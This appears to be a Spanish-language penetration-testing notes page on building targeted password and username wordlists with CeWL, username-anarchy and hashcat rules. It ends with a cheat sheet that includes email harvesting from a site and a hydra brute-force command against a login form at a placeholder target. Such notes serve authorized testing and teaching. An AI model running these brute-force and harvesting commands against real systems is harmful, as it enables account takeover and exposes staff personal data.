---
tags:
  - bruteforce
  - wordlists
---
## Conceptos Clave (TL;DR)

* Las wordlists genéricas fallan contra objetivos con contraseñas específicas del contexto; generar listas a medida sube drásticamente la tasa de acierto.
* **CeWL** rastrea el sitio web del objetivo y extrae palabras reales (productos, jerga, nombres) para construir un diccionario de contraseñas contextual.
* **username-anarchy** genera posibles nombres de usuario a partir de nombres reales (de OSINT/staff) aplicando convenciones comunes (`jperez`, `perez.j`, etc.).
* El flujo ideal combina usuarios derivados (username-anarchy) + contraseñas contextuales (CeWL) + mutaciones (reglas) para un ataque dirigido.

## Herramientas Clave

* **CeWL**: Spider que genera wordlist desde una web.
* **username-anarchy**: Generador de nombres de usuario.
* **hashcat --stdout + reglas**: Mutar la salida de CeWL.

## Metodología Paso a Paso

### Fase 1: Wordlist de contraseñas con CeWL
Rastrear el sitio del objetivo con una profundidad dada y una longitud mínima de palabra para extraer términos candidatos.

### Fase 2: Lista de usuarios con username-anarchy
A partir de nombres reales obtenidos en la fase de Staff/OSINT, generar todas las variantes de username plausibles.

### Fase 3: Combinar y mutar
Aplicar reglas a la salida de CeWL (añadir años/símbolos) y lanzar el ataque de login con ambas listas.

## Cheat Sheet de Comandos

```bash
# CeWL: extraer palabras del sitio (profundidad 2, mínimo 6 letras)
cewl -d 2 -m 6 -w cewl.txt https://example.com

# CeWL incluyendo correos y metadatos
cewl -d 2 -m 5 --with-numbers -e --email_file emails.txt -w words.txt https://example.com

# Mutar la wordlist contextual con reglas
hashcat --stdout cewl.txt -r /usr/share/hashcat/rules/best64.rule > cewl_mutated.txt

# username-anarchy: generar usuarios desde nombres reales
./username-anarchy -i nombres.txt > users.txt
./username-anarchy John Smith            # variantes para un nombre concreto

# Uso en el ataque (ejemplo con hydra)
hydra -L users.txt -P cewl_mutated.txt <TARGET_IP> http-post-form "/login:user=^USER^&pass=^PASS^:Invalid"
```

## "Gotchas" y Troubleshooting

* **Profundidad de CeWL**: `-d` muy alto tarda mucho y sale del scope; 2 suele bastar. `-m` filtra palabras demasiado cortas.
* **Convención de usuarios**: username-anarchy genera muchas variantes; si ya conoces el patrón corporativo (de un correo), filtra a ese formato para reducir ruido.
* **Contexto > tamaño**: Una wordlist pequeña y contextual (CeWL del propio sitio) suele acertar antes que rockyou entero.
* **Combinar con reglas**: Las contraseñas basadas en términos corporativos casi siempre llevan sufijos (`Empresa2024!`); mutar con reglas es clave.
